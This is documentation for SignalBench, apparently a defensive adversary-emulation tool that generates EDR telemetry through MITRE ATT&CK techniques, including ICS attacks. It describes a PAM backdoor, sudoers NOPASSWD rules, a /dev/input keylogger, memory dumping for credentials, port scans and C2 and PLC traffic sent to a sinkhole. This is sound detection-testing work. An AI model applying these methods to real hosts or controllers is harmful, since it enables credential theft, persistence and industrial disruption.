# SignalBench - Technique Documentation

> **Linux validation update:** current registry implementations of
> T1059.004, T1059.006, T1552.001, T1543, T1486-RANSOM and **System Network
> Configuration Discovery** (T1016, not DNSRecon) are described in
> [CORTEX-LINUX-VALIDATION.md](CORTEX-LINUX-VALIDATION.md).
> Their sections below describe what the registered (validation adapter)
> implementations do; the guide has the lab procedure and the evidence
> format. They use bounded synthetic fixtures and report telemetry/alerts as
> unverified. The legacy reverse-shell, live-credential, arbitrary-command
> and service-activation paths are not invoked.
> See [the registry audit](CORTEX-LINUX-COVERAGE.md) for remaining risks.

This document provides detailed information about each MITRE ATT&CK technique implemented in SignalBench, explaining how they work, what telemetry they generate, and what artefacts they create.

## MITRE ATT&CK Matrices (--matrix)

Every technique names its ATT&CK matrix: Enterprise or ICS (`Technique::matrix`; `"matrix"` in [attack-scenarios.json](attack-scenarios.json)). The techniques documented below are Enterprise, except those of the [ATT&CK for ICS section](#attck-for-ics) at the end (37, over S7comm, Modbus/TCP and the other protocols named there). `signalbench list` prints a **MITRE ATT&CK ENTERPRISE** section then a **MITRE ATT&CK FOR ICS** section; `--matrix enterprise|ics|all` narrows it.

| Command | Default matrix | Effect of `--matrix` |
|---------|----------------|----------------------|
| `list` | all | `enterprise` or `ics` prints that section only |
| `category <c> ...`, `category ALL_CAPS` | enterprise | `ics` selects ICS tactics, `all` both (a name both have, such as `discovery`, selects from both) |
| `category ics-<tactic>` | ics | none: `ics-discovery` is ICS's discovery whatever `--matrix` says |
| `run <id or name>` | Enterprise first, then ICS | `enterprise` or `ics` looks in that matrix only |

The ICS tactics are valid categories as `ics-<tactic>` (`ics-collection`; the name `list` prints), or by their own name with `--matrix ics`: collection, command_and_control, discovery, evasion, execution, impact, impair_process_control, inhibit_response_function, initial_access, lateral_movement, persistence, privilege_escalation. Because Enterprise is always searched first and `category` defaults to Enterprise, an ICS technique can never displace an existing selection: one whose name an Enterprise technique also has ("Automated Collection", "Exploitation for Privilege Escalation") is reached only with `--matrix ics` (or in its `ics-` category); one whose name, ID and slug are its own is found by `run` without it. The matrix is never inferred from the ID (ATT&CK for ICS has T1691-T1695 and T1701 as well as T08xx).

ICS techniques reach the network only through the ICS target guard (`safety::ics_target`), which no flag overrides: traffic goes to the service's sinkhole name (`s7.signalbench.sigre.xyz` for S7comm, `sinkhole.signalbench.sigre.xyz` for Modbus and other bare-address services, resolved through the system resolver) or to the Voltron peer of an authenticated dispatch; a literal IP, a `--config` host and the 198.135.184.22 fallback (also as IPv4-mapped or NAT64 IPv6) are refused. A sinkhole name that resolves to an address that is not a public one (private, 100.64/10, loopback, link-local; NAT64 and 6to4 forms of them) is refused as well, whether DNS or `/etc/hosts` gave it: a forged DNS answer must not turn the name into a real PLC. For a lab sinkhole, name its address in the environment ([below](#a-lab-sinkhole-for-ics)). The sinkhole name is read from `/etc/hosts` when listed there, else asked of DNS as an absolute name (`s7.signalbench.sigre.xyz.`), so no resolver `search` domain is ever appended. Every request is decoded (Modbus TCP ADUs, Schneider's UMAS included; TPKT, COTP and S7comm; IEC 104, MMS, DNP3, EtherNet/IP, PCOM, TriStation, MQTT, the proxy's CONNECT, the web pages' GET and the FTP and Telnet logins) before it is sent: `send_read` sends only known reads and session set-up; every state-changing request (write, STOP/start, download, upload, password, the UMAS PLC reservation, and any function code the guard does not know) goes only through `send_state_change`, which logs what it decodes and refuses a label the request contradicts. Resolution, connection and every send and receive are bounded by the caller's timeout. ICS techniques are defined and registered only in `src/techniques/ics/` (the registry is the Enterprise list then that module's list), and tests/ics_target_safety.rs scans every file there: no socket, resolver, process, `unsafe`, FFI, macro or other network crate (also under a `use ... as` rename, a raw identifier or a global `::` path), no way to make a Voltron peer, and no `crate::` path but the guard's typed API, the technique types and the guarded log helpers.

### A lab sinkhole for ICS

To run the ICS techniques against your own responder, point the names at it in `/etc/hosts` **and** say that this address is your lab's, in `SIGNALBENCH_ICS_LAB_SINKHOLE` (several addresses: comma-separated):

```bash
echo '10.0.0.66 s7.signalbench.sigre.xyz sinkhole.signalbench.sigre.xyz' | sudo tee -a /etc/hosts
sudo env SIGNALBENCH_ICS_LAB_SINKHOLE=10.0.0.66 signalbench suite ics-s7-attack-chain
```

The variable takes the address itself, not a yes: any other private address stays refused. It is read from the environment of the process that sends the traffic -- for a Voltron dispatch without a victim, the attacker's client -- and no parameter, `--config`, hive dispatch or `--force` sets it. A Voltron victim needs no entry: its address comes from the authenticated dispatch.

## Destructive operations & lockout risks (read first)

SignalBench exercises EDR/XDR telemetry by simulating attacker-class behaviour.
A handful of techniques perform writes that, if they went wrong, could lock an
operator out of the host.  After a real-world PAM Backdoor (T1556.003) incident
locked a test host out of every login path (SSH and console) by overwriting
`pam_unix.so` with a non-functional stub, the codebase added a defence-in-depth
chokepoint at `src/safety.rs::destructive_write`.

**Guarantees the safety chokepoint provides** (enforced at runtime, NOT overridable by `--force`):

- Signalbench will **never overwrite a real PAM module** (`pam_unix.so`,
  `pam_systemd.so`, etc.).  An explicit deny-list of ~45 real module names is
  consulted before any cp.
- Signalbench will **never overwrite a pre-existing file** under a protected
  directory (`/lib*/security/`, `/lib/systemd/system/`, `/boot/`, `/sbin/`,
  `/usr/sbin/`).
- Signalbench will **never overwrite** `/etc/passwd`, `/etc/shadow`,
  `/etc/group`, `/etc/sudoers`, or core PAM stacks (`/etc/pam.d/login`,
  `/etc/pam.d/common-*`, `/etc/pam.d/system-auth`).
- Cleanup will **never delete** a file at any of the paths above, even if a
  metadata file claims signalbench created it.  Cleanup that would touch a
  protected path logs `[REFUSED]` and leaves the file in place.

**Techniques that perform destructive system writes**:

| Technique | Writes to | Safety mechanism |
|---|---|---|
| T1556.003 PamBackdoor | `/lib*/security/<module>`, `/etc/pam.d/sshd` | Default `module_name=pam_signalbench_backdoor.so`; refuses any real PAM module name (deny-list); refuses to overwrite pre-existing files; `/etc/pam.d/sshd` backed up before append; cleanup never removes protected paths |
| T1098 AccountManipulation | `/etc/passwd` (via `usermod`), user groups, `~/.ssh/authorized_keys` | Default `test_username=signalbench_testuser`; refuses any username not prefixed `signalbench_` or `sb_`; refuses if username matches the invoking `$SUDO_USER` / `$USER` |
| T1136.001 LocalAccountCreation | `/etc/passwd`, sudo/wheel group | Refuses if target username already exists; cleanup `userdel`s only after a successful create within the same execute() |
| T1110.002 SSHBruteForce | `/etc/passwd` (test user only) | Hardcoded `signalbench_brute_test` username; cleanup gated by `user_created` flag in state file |
| T1548.003 SudoersModification | `/etc/sudoers.d/99-signalbench-test` | Rules in force grant only `id`, `whoami` and `/bin/true`; the attacker's rules (`NOPASSWD: ALL`, python3 for www-data) are comments; validated with `visudo`; cleanup removes only the signalbench-named file and copies nothing back |
| T1562.001 DisableSecurityTools | nothing | Muted: it reports `UNSUPPORTED` and starts no process, with `--force` too |

**The files a run makes** (`utils::run_files`, `utils::bounded`). SignalBench runs as root on hosts with other users, so every technique keeps to these rules:

- A directory a technique works in is made new for each run, mode 0700, with a random suffix after the documented name: `/tmp/signalbench_cmd_exec` in a parameter's default means `/tmp/signalbench_cmd_exec_<random>/`. The result or the log says which one it was. File names inside it are the documented ones.
- A directory you name must be yours alone if it exists: owned by the user running SignalBench and not writable by anybody else, at any level of the path. The defence evasion, execution, C2, network, discovery, collection, credential access and lateral movement techniques (`output_dir`, `work_dir`, `hijack_directory`) work at exactly that path, created if it is not there and otherwise left in place: cleanup removes only the files the run made in it. The privilege escalation, container, kernel, persistence, impact and software techniques take it as a base name and work in a new `<path>_<random>/` beside it; T1505.003 makes its new directory inside `web_root`.
- A file you name (`log_file`, `output_file`, `dump_file`, `data_file`, ...) is refused if anything is already there, a link included. No existing file is ever overwritten.
- Every file is owner-only (0600) from the moment it exists.
- Something downloaded is executed only when that very download succeeded (curl runs with `-f`), and only from the run's own directory. Python runs with `-I`.
- A run that ends in an error removes what it made and undoes what it changed before it returns; a cleanup that could not put something back is an error and keeps the backup.
- Every command has a time limit (120 s unless a technique sets another, 30 s in a cleanup), and outside a cleanup it stops at once on a Ctrl-C; only those that rewrite the system's own files (useradd, usermod, crontab, ldconfig) finish first.

**Pre-flight safety check** (`safety::check_environment`) warns about leftover state from a prior incomplete run:

- `/etc/pam.d/sshd.signalbench-backup*` files -> previous PamBackdoor run did
  not complete cleanup; review `/etc/pam.d/sshd` for stray backdoor lines.
- `/var/lib/signalbench_pam_*` directories -> a PamBackdoor run that did not
  put `/etc/pam.d/sshd` back; the directory holds the backup of it.
- `/tmp/signalbench_pam_*.so`, `/tmp/signalbench_pam_backdoor_*.json` files ->
  leftovers of 1.8 and older.
- `pam_unix.so` missing from every PAM module directory -> host authentication
  is broken; CRITICAL warning printed with the exact apt-get / dnf reinstall
  command to recover.

**Recovery procedure** if PamBackdoor ever locks a host out (should be impossible after the safety chokepoint landed; documented here for historical reference and bare-metal recovery):

```bash
# From rescue boot / single-user / out-of-band root console:
apt-get install --reinstall libpam-modules libpam0g libpam-runtime   # Debian/Ubuntu
dnf reinstall pam pam-libs                                           # RHEL/Fedora

# Clean any stray PamBackdoor lines from /etc/pam.d/sshd
grep -i signalbench /etc/pam.d/sshd
sed -i '/SIGNALBENCH-PAM-BACKDOOR/,+1d' /etc/pam.d/sshd
sed -i '\|signalbench_pam_.*\.so|d' /etc/pam.d/sshd

# Or put it back whole from the run's backup
# cp -p /var/lib/signalbench_pam_*/signalbench_pam_backup_*.bak /etc/pam.d/sshd

# Remove leftover artefacts
rm -rf /var/lib/signalbench_pam_* /tmp/signalbench_pam_*

# Refresh dynamic linker cache
ldconfig
```

## Multi-Category Support

SignalBench supports executing multiple technique categories in a single command, enabling comprehensive telemetry generation across multiple tactics:

```bash
# Generate telemetry for techniques from multiple categories simultaneously
signalbench category discovery execution credential_access --dry-run

# Generate telemetry for all available categories for maximum coverage
signalbench category discovery execution credential_access defense_evasion privilege_escalation command_and_control exfiltration
```

This capability allows security teams to generate realistic telemetry patterns that span multiple tactics within the MITRE ATT&CK framework for analytics development and training scenarios.

## Important: Telemetry Generation Design

SignalBench executes actual OS commands that emulate technique-aligned activity patterns whilst remaining safe and non-destructive. This approach generates realistic endpoint telemetry for security analytics:

- Execute actual system commands to generate realistic telemetry
- Establish real network connections for network-based techniques
- Manipulate real files and processes on the system (within controlled parameters)
- Clean up after themselves to leave the system in its original state

This approach generates more realistic endpoint telemetry compared to simple simulations. When running these techniques in an environment with security products, generated signals may be observable depending on sensor configuration and coverage. Many modern security products are simulation-aware and may not generate alerts for research tools by design.

## Cleanup Behaviour and Debugging

By default, SignalBench automatically cleans up all artefacts after technique execution to leave the system in its original state. This ensures no files, directories, or configuration changes persist after telemetry generation.

**However a run ends, it is cleaned up:**

- Ctrl-C, SIGTERM and SIGHUP (the terminal closed, an SSH session dropped): signalbench waits up to 120 s for the technique in flight to return, runs its cleanup and exits 130; nothing new starts. The next process of a `--chain` is told to do the same. A second signal is ignored meanwhile. Started with `nohup`, SIGHUP stays ignored and the run goes on.
- An error, or a crash inside a technique: what it had made or changed until then is cleaned up, and the message says so (`...; cleaned up what it had made (<paths>)`). If that fails too, the run counts as a cleanup failure and the message says what is left; a backup that could not be put back is kept, and named.
- A technique that has not returned after an hour (or after its `timeout_seconds`, if that is longer) is given up on and cleaned up.
- A Voltron dispatch the hive aborts ends, is cleaned up and reports Aborted once.
- Output that can no longer be written (`signalbench ... | head`) is dropped; the run goes on to its cleanup.

Only SIGKILL and SIGQUIT (`Ctrl-\`) end it with no cleanup.

**The process itself:** signalbench runs with umask 077, so whatever a technique or a command it starts creates is readable by its owner only. As root it drops PATH directories that another user could change (each is logged), and refuses a `--config` file or named pipe that belongs to another user (the one who ran `sudo` excepted) or that others can write to. A directory or file that an ACL lets another user write to counts as one they can change. `"global": {"dry_run": true}` in the configuration is the same as `--dry-run`.

For debugging and artefact analysis, you can preserve all artefacts using the `--no-cleanup` flag:

```bash
# Preserve artefacts for inspection
signalbench run T1059.004 --no-cleanup

# Preserve artefacts when running multiple categories
signalbench category discovery execution --no-cleanup
```

When `--no-cleanup` is used, SignalBench will:
- Skip all cleanup operations after technique execution
- Display the full list of preserved artefacts with their paths
- Leave files, directories, and configuration changes on disk for analysis, after an error too (the message lists them)

This is particularly useful for:
- Examining the exact artefacts generated by each technique
- Debugging technique implementations
- Analysing telemetry patterns in detail
- Training scenarios where artefact inspection is desired

## Force Mode (--force)

Force mode enables maximum telemetry generation by bypassing all environment pre-checks and running ALL available methods for each technique:

```bash
# Run single technique with force mode
signalbench run T1003.001 --force

# Run category with force mode
signalbench category credential_access --force

# ALL_CAPS meta-category (automatically enables force mode)
signalbench category ALL_CAPS
```

When force mode is enabled:
- All capability checks are bypassed (CAP_SYS_ADMIN, CAP_SYS_MODULE, etc.)
- Tools are attempted even when not found on PATH (attempt generates telemetry)
- Fallback patterns run BOTH primary AND secondary methods (e.g., gcore AND /proc/mem)
- Container escape techniques attempt all operations regardless of container detection
- File deletion runs shred AND wipe AND rm for maximum detection surface

Force mode never lifts a safety rule: the destructive-write guard, the ICS target guard, the refusals of existing or unsafe paths, the kernel settings that T1611.012 and T1611.014 open but never write, and the mute of T1562.001 hold with it too.

Force mode is particularly useful because:
- Failed operations still generate detection telemetry (security products see the attempt)
- Maximum coverage testing regardless of environment conditions
- EDR/XDR evaluation with guaranteed signal generation

## ALL_CAPS Meta-Category

The ALL_CAPS meta-category runs ALL techniques across ALL categories with force mode automatically enabled:

```bash
signalbench category ALL_CAPS [--dry-run]
```

This is a tribute to MF DOOM (1971-2020) - "JUST REMEMBER ALL CAPS WHEN YOU SPELL THE MAN NAME"

Features:
- Executes every implemented technique in sequence
- Force mode is automatically enabled
- Maximum telemetry coverage in a single command
- Comprehensive security product evaluation

## Debug Mode (--debug)

Debug mode enables verbose logging without requiring environment variables:

```bash
signalbench run T1003.001 --debug
signalbench category discovery --debug
```

This replaces the need to set `RUST_LOG=debug` environment variable.

## Chain Execution Mode (--chain)

Chain mode builds a genuine parent/child process tree across a sequence of techniques. Each technique spawns the next as a child process rather than executing all techniques within the same process, producing realistic multi-stage process genealogy in endpoint telemetry.

Availability: `signalbench run`, `category` and `suite`. Not available in Voltron Mode.

```bash
# Chain a single technique (chain-of-one, still renames the process)
signalbench run T1003.001 --chain

# Chain all techniques in a category
signalbench category credential_access --chain

# Chain across multiple categories
signalbench category discovery credential_access execution --chain

# Combine with other flags
signalbench category discovery execution --chain --force --delay-cleanup 5
```

`category --chain` (`ALL_CAPS` and each `--matrix` too) runs the techniques the same command runs without `--chain`. The Voltron-only ones (T1021.004-PROTO, T1021.005-PROTO, T1692.001-TRISTATION, T1692.001-TRITON) are left out, each with a `[SKIP]` line that says how to run it, and are not in the announced number and list. If nothing is left, it says so, exits 1 and writes no session file. `run` and `suite` chain every technique they are given.

How it works:

1. The first process writes all queued techniques to a session file, `/tmp/signalbench_chain_<random>/chain.txt` (directory 0700, file 0600), one per line: the TTP ID (`ics:<id>` for an ATT&CK for ICS technique), or the name where two techniques share an ID (T1016, T1059), so that each of them runs. `run` keeps the ID or name it was given for an Enterprise technique. It then exports the path via the `SIGNALBENCH_CHAIN_FILE` environment variable.
2. The current process renames itself to the technique ID using `prctl(PR_SET_NAME)` (Linux), so it appears in `ps` and `pstree` under the TTP ID with dots replaced by dashes (e.g. `T1003-001`). The 15-character kernel limit applies; longer IDs are truncated.
3. After executing its technique, the process pops the next entry from the chain file and spawns a child `signalbench` process with `argv[0]` set to the next TTP alias, always made from the ID. All flags (`--dry-run`, `--no-cleanup`, `--force`, `--debug`, `--delay-cleanup`, `--config`) propagate to every child in the chain. A pipe given as the configuration (`--config <(...)`) can be read only once: the first process keeps what it says in `config.json` beside the chain file (0600), passes that path on, and it is deleted with the chain file.
4. The child repeats this sequence, producing a process tree where each TTP is a direct child of the preceding one.
5. A technique that fails or is partial does not stop the chain. Its process records it in `failed.txt` beside the chain file, starts the next technique and exits 0, so that it is not taken for a crash.
6. When the chain file is empty the last process deletes it, or leaves that to the first process if a failure is recorded. On SIGINT, SIGTERM or SIGHUP the process passes the signal on to its child, waits for the technique in flight and its cleanup (up to about 150 s), removes the chain file and exits 130; no further technique starts.
7. If any child process exits with a non-zero code (it crashed or could not read its configuration) the chain is aborted and the chain file is deleted. An incomplete cleanup is reported in the same way, but only after the techniques that follow it have run. The chain also stops if the signalbench executable was replaced or deleted since it started: the next process is started only from the file that is running.

The exit code of a chain is that of its first process, the command you started, and means what it means without `--chain`:

- 0: every technique ran, was planned (`--dry-run`) or was skipped (a tool, privilege or service is missing), and every cleanup was complete.
- 1: a technique failed or was partial, a cleanup was incomplete, or the chain was aborted. When the chain ran to its end, its last line names the techniques that failed or were partial: `SignalBench failed: chain finished with 1 of its 3 techniques failed or partial: T1098 FAILED`. When it was aborted, that line starts with `SignalBench failed: Chain aborted`, and the techniques after the crash have not run.
- 130: SIGINT, SIGTERM or SIGHUP.

In earlier versions a chain exited 0 after a failed or partial technique.

This mode is intended for generating multi-stage attack telemetry where process lineage is meaningful to the detection use case. Single-technique runs still benefit from process renaming even when no chaining occurs.

## Suite Execution Mode (suite)

The `suite` subcommand runs a named group of related techniques in sequence, with an automatic step delay between each:

```bash
signalbench suite <suite_name> [--dry-run] [--force] [--step-delay N]
```

Available suites:

| Suite name | Techniques | Description |
|------------|------------|-------------|
| `c2-framework-profiling` | T1071-IOC-HTTP, T1071-IOC-STRATUM, T1071-IOC-ASYNCRAT, T1071-IOC-DNS, T1572-SOFTETHER | Full C2 framework traffic profile: HTTP beaconing (10 frameworks and a web shell probe), Stratum mining sessions, AsyncRAT TLS handshake, DNS channel probes, SoftEther/PacketiX VPN tunnel simulation |
| `network-port-scan` | T1046-COMMON, T1046-HIGH-VALUE | Two-phase port scan: common ports (1-1024 plus backdoor ports) then targeted high-value service ports |
| `ot-malware-check-ins` | T1071-IOC-HAVEX, T1071-IOC-STUXNET, T1071-IOC-BLACKENERGY, T1071-IOC-TELEBOTS, T1071-IOC-DRAGONFLY, T1071-IOC-VPNFILTER, T1071-IOC-VOLTTYPHOON, T1071-IOC-KAPEKA, T1071-IOC-HADES | Malware check-ins over HTTP to the sinkhole's port 80: 19 requests, and 19 more with the servers the malware itself used named in the Host header. The first eight are known from attacks on energy, industry and other infrastructure; Hades is not an OT threat |
| `ics-s7-attack-chain` | T0888-S7, T0868-S7, T0861-S7, T0801-S7, T0877-S7, T0845-S7, T0836-S7, T1692.001-S7, T0858-S7, T0843.003-S7, T0816-S7 | ATT&CK for ICS kill chain over S7comm against the sinkhole, which answers as a Siemens S7-300: identify, operating mode, blocks and tags, process values, I/O image, program upload, modify a parameter, command outputs, STOP and restart, program download, device restart -- each change put back |
| `ics-modbus-attack-chain` | T0888-MODBUS, T0868-MODBUS, T0861-MODBUS, T0801-MODBUS, T0877-MODBUS, T0836-MODBUS, T1692.001-MODBUS, T0858-MODBUS | ATT&CK for ICS kill chain over Modbus/TCP and UMAS against the sinkhole, which answers as a Modicon M580: identify, operating mode, project and memory map, process values, I/O image, modify set points, command coils, STOP and START -- each change put back |
| `ics-protocol-flows` | T0888-WEB, T0846-MODBUS, T1692.001-IEC104, T1692.001-MMS, T1692.001-DNP3, T1692.001-ENIP, T1692.001-PCOM, T0816-MODBUS, T1694.001-SEL, T1071.005-MQTT | The standard information flows of control networks to the sinkhole, each protocol's own commands and nothing said of good or bad. T1692.001-TRISTATION is left out: it is UDP, which never goes to the sinkhole, and needs a Voltron victim |
| `ics-named-attacks` | T1692.001-INDUSTROYER, T1692.001-INDUSTROYER2, T1692.001-COSMICENERGY, T0836-FROSTYGOOP, T1692.001-FORESCOUT, T0858-CYBERAV3NGERS, T1071.005-IOCONTROL, T0858-POLAND, T1110.001-S7 | The malware and the published attacks on control networks, to the sinkhole, each with the methods SignalBench can send; what is left out is in each one's section. T1692.001-TRITON is left out: it is UDP and needs a Voltron victim |

Suites are equivalent to running each technique individually with `signalbench run`. The step delay (default 5 s) is applied between techniques and can be overridden with `--step-delay N`.

```bash
# C2 framework profiling with 10-second inter-technique pause
signalbench suite c2-framework-profiling --step-delay 10

# Two-phase port scan dry run
signalbench suite network-port-scan --dry-run
```

## Step Delay (--step-delay)

The `--step-delay <seconds>` flag inserts a pause between each technique in `suite` and `category` batch runs:

```bash
# 30-second gap between each command-and-control technique
signalbench category command_and_control --step-delay 30

# 10-second gap between each technique in the C2 profiling suite
signalbench suite c2-framework-profiling --step-delay 10
```

This is useful when the target security product needs time to process and generate alerts before the next technique begins, or when preventing technique overlap in SIEM telemetry windows.

## DISCOVERY Techniques

### T1082 - System Information Discovery

Description:  
Emulates system information discovery activities that generate telemetry patterns associated with reconnaissance behaviour.

How it works:
1. Executes various system information commands
2. Collects details about the operating system, hardware, kernel, and installed packages
3. Saves all gathered information to a log file for telemetry analysis
4. Concludes with a shell-driven recon batch (`uname -a; id; hostname; cat /etc/os-release; uptime; w`) executed through `/bin/sh -c` so the recon commands appear under a shell parent rather than directly under signalbench

Parameters:
- `output_file`: Path to save the system information
- `commands`: Comma-separated list of commands to run (default: `uname -a,hostnamectl,cat /etc/os-release,lscpu,free -m,df -h`)

Artefacts: 
- System information output file (cleaned up automatically after execution)

Observable patterns:
- Multiple system information commands executed in rapid succession
- Creation of files containing comprehensive system details
- A `/bin/sh -c` parent process invoking the canonical recon one-liner

### T1016 - System Network Configuration Discovery

Description:
Runs a bounded, fixed set of read-only network configuration commands and
discards their output, reporting missing tools, nonzero exits and completed
phases individually. Registered through the validation adapter (`src/techniques/validation/mod.rs`), which replaces the legacy implementation; it is not run. The DNSRecon technique below
shares the ID and is not wrapped.

How it works:
1. Creates a new private session directory under `workspace_parent`, `signalbench-lab-<run id>/` (mode 0700; `owner.json`, `evidence.json` and `data/`)
2. Runs `ip link show`, `ip addr show`, `ip route show`, `ip neigh show` and
   `ss -tuln`, each from `data/`, with stdin, stdout and stderr discarded, an environment of `PATH` and `LC_ALL=C` alone, in its own process group and bounded to 5 seconds (the whole run to 30)
3. Records each as its own phase (`interfaces`, `addresses`, `routes`,
   `neighbours`, `listening_sockets`): executed, failed, or unavailable when
   the tool is missing

Parameters:
- `workspace_parent` (default `/tmp`): an existing absolute lab directory, under which the new session directory is made. No symlink, `.` or `..` components; `/`, `/etc`, `/usr`, `/bin`, `/sbin`, `/lib`, `/lib64`, `/boot`, `/proc`, `/sys`, `/dev`, `/run` and the safety module's protected paths are refused

Any other parameter (the old `output_file` and `commands` among them; Voltron's three transport fields aside) is refused before anything runs, dry run included: `T1016 no longer accepts '<name>'; use workspace_parent ...`.

Artefacts:
- The session directory: cleanup removes `data/` and keeps `owner.json` and `evidence.json` for correlation (`--no-cleanup` keeps `data/` too)

Detection opportunities:
- `ip` and `ss` child processes of signalbench in quick succession, their
  working directory a `signalbench-lab-*/data` directory
- `evidence.json` records each phase's operation, status, child PID and exit code -- operations, not sensor receipt or alert generation ([CORTEX-LINUX-VALIDATION.md](CORTEX-LINUX-VALIDATION.md))

### T1016 - DNS reconnaissance or enumeration via DNSRecon

Description:  
Creates and executes a benign DNS reconnaissance script to simulate enumeration of domain information.

How it works:
1. Creates a Python script named `signalbench-dnsrecon.py` in the run's private directory and runs it with `python3 -I`
2. The script performs DNS lookups on common subdomains for a target domain
3. Results are logged to a file showing discovered DNS records
4. This is a simulated technique that doesn't use comprehensive scanning tools

Parameters:
- `domain`: Target domain to perform reconnaissance on (default: `simonsigre.com`)
- `output_dir`: Directory for the script and its log. Default: a new private directory, `/tmp/signalbench_dnsrecon_<random>`. A directory you name is created (0700), or, if it exists, must be yours and not writable by anyone else

Artefacts:
- Python DNS reconnaissance script (cleaned up automatically after execution)
- DNS scan results file (cleaned up automatically after execution)

Detection opportunities:
- Creation and execution of DNS query scripts
- Multiple DNS queries in rapid succession
- Pattern of subdomain enumeration activities

### T1046-COMMON - Network Service Discovery (Common Ports)

Description:  
Executes real port scanning across the common service range (TCP 1-1024) plus a set of well-known backdoor ports, directing traffic to the sinkhole host. Run as part of the `network-port-scan` suite for a two-phase coverage sweep.

How it works:
1. Resolves the sinkhole IP from `sinkhole.signalbench.sigre.xyz` (fallback: 198.135.184.22)
2. Performs TCP connect probes against ports 1-1024, 1337, 4444 and 31337, up to 100 at once, 400 ms each. Port 22 of the sinkhole is left out: it is the server's own SSH, not a test service
3. Sends UDP probes to ports 53, 123, 161, and 514
4. Records open/closed/filtered state per port and detected service banner in a scan log

Parameters:
- `target_hosts`: Comma-separated target IPs (default: resolved sinkhole IP)
- `output_file`: Path to save scan results (default: `/tmp/signalbench_t1046_common.log`)

Artefacts:
- Scan results log file at `/tmp/signalbench_t1046_common.log` (cleaned up automatically)

Detection opportunities:
- High-volume concurrent TCP connection burst across the full common-port range (1026 probes at the sinkhole, 1027 elsewhere, up to 100 simultaneous)
- SYN packets to well-known backdoor ports (1337, 4444, 31337) from a user-space process
- IDS/IPS port-sweep signatures triggered by the 1-1024 range

Suite: `signalbench suite network-port-scan` runs T1046-COMMON then T1046-HIGH-VALUE.

### T1046-HIGH-VALUE - Network Service Discovery (High-Value Ports)

Description:  
Executes targeted port scanning against 100+ high-value service ports associated with databases, container orchestration APIs, message queues, VPN endpoints, and industrial protocols.

How it works:
1. Resolves the sinkhole IP from `sinkhole.signalbench.sigre.xyz`
2. Probes a curated list of high-value ports: databases (MySQL 3306, PostgreSQL 5432, MongoDB 27017, Redis 6379, Cassandra 9042, Elasticsearch 9200), container/orchestration APIs (Docker daemon 2375/2376, Kubernetes API 6443, etcd 2379/2380), message queues (RabbitMQ 5672, Kafka 9092, MQTT 1883), VPN endpoints (OpenVPN 1194, IPsec 500/4500, L2TP 1701), and IoT/industrial protocols (Modbus 502, BACnet 47808). Port 22 of the sinkhole is left out: it is the server's own SSH, not a test service
3. Sends protocol-specific banner probes to selected open ports (SSH, HTTP, MySQL, PostgreSQL, Redis, MongoDB)
4. Records service identification results and banner data in a scan log

Parameters:
- `target_hosts`: Comma-separated target IPs (default: resolved sinkhole IP)
- `output_file`: Path to save scan results (default: `/tmp/signalbench_t1046_highvalue.log`)

Artefacts:
- Scan results log file at `/tmp/signalbench_t1046_highvalue.log` (cleaned up automatically)

Detection opportunities:
- TCP connect attempts to database ports from a non-database process
- Probes to container orchestration APIs (Docker daemon, Kubernetes API server)
- Protocol-specific banner grabs (SSH handshake, HTTP GET, Redis PING)
- IDS signatures for Kubernetes/Docker port enumeration patterns

Suite: `signalbench suite network-port-scan` runs T1046-COMMON then T1046-HIGH-VALUE.

### T1049 - System Network Connections Discovery

Description:  
Executes network connection discovery commands to enumerate active connections, understand data flow, and identify potential lateral movement paths.

How it works:
1. Executes various connection-gathering commands (netstat, ss, lsof)
2. Logs all current network connections, listening ports, and associated processes
3. Creates a comprehensive network connections map
4. Concludes with a shell-driven recon batch (`ss -tunap; netstat -tunap; lsof -i | head -50`) executed through `/bin/sh -c` and piped, so the commands appear under a shell parent

Parameters:
- None

Artefacts:
- Network connections log file (cleaned up automatically after execution)

Detection opportunities:
- Process monitoring can detect network connection discovery commands
- Multiple network-related commands executed in sequence
- A `/bin/sh -c` parent invoking the canonical connection recon pipeline

## CREDENTIAL_ACCESS Techniques

### T1003.001 - Memory Dumping

Description:  
Executes REAL memory dumping techniques against running processes to extract credentials, replicating techniques used by attackers to steal passwords and tokens from memory.

How it works:
1. Attempts to attach to target process using ptrace/strace for memory access
2. Enumerates /proc/[pid]/maps to identify readable memory regions
3. Uses gcore (if available) to create process memory dumps
4. Reads directly from /proc/[pid]/mem using dd for memory extraction
5. Searches extracted memory for credential patterns (password, token, key, auth)
6. Creates session-specific dump directories with realistic artefacts

Parameters:
- `target_pid`: PID of process to dump memory from (0 = self)
- `dump_file`: Path to save the memory dump file

Artefacts: 
- Memory dump, maps and analysis files, owner-only, in `/tmp/signalbench_memory_dump_<random>/`; the memory regions, the core gcore writes and the strace log in `/tmp/signalbench_memory_<random>/` (cleaned up automatically after execution). strace is attached for three seconds.

Detection opportunities:
- Suspicious process accessing memory of other processes
- Reading of process memory files
- Creation of large memory dump files

### T1056.001 - Keylogging

Description:  
Executes REAL keylogging techniques by accessing input devices and capturing keyboard events to harvest credentials and sensitive information.

How it works:
1. As root, tries `/dev/input/event0` to `event15`. Not root, or with no device readable (and always with `--force`), it reads the user's shell and client history files and the last lines of `/var/log/auth.log` instead
2. Attempts to read from keyboard device files for keystroke capture
3. Each `dd` reader is launched daemonised via `nohup ... &` from a short-lived shell: the spawning shell exits immediately, leaving `dd` reparented to init (PPID=1), which matches the orphaned-daemon pattern real keyloggers produce
4. Records captured keystrokes with timestamps in a log file
5. Identifies potential credentials in captured input patterns

Parameters:
- `log_file`: Path to save the keylogger output
- `capture_duration`: Duration to capture from EACH /dev/input device (seconds) when running as root (default: `5`)

Artefacts:
- Keylogger log file and the raw captures in `/tmp/signalbench_keylog_<random>/`, all owner-only (cleaned up automatically after execution)

Detection opportunities:
- Processes reading from keyboard device files
- Orphaned `dd` processes with PPID=1 reading `/dev/input/event*`
- File creation with credential-like content

### T1552.001 - Credentials in Files

Description:
Credential-file access against session-owned synthetic fixtures only: fixed
grep patterns, no matches retained, never live home, `/etc` or `/proc`
credentials. Registered through the validation adapter (`src/techniques/validation/mod.rs`), which replaces the legacy implementation; it is not run.

How it works:
1. Creates a new private session directory under `workspace_parent`, `signalbench-lab-<run id>/` (mode 0700; `owner.json`, `evidence.json` and `data/`)
2. Writes three synthetic fixtures under `data/credentials/`: `.env`
   (`PASSWORD=SIGNALBENCH_FAKE_NOT_A_SECRET`,
   `API_TOKEN=SIGNALBENCH_SYNTHETIC`), `aws.ini`
   (`aws_access_key_id=AKIA0000000000000000`,
   `aws_secret_access_key=SIGNALBENCH_FAKE_VALUE`) and `key.txt` (a
   `-----BEGIN PRIVATE KEY-----` line over one that is no key)
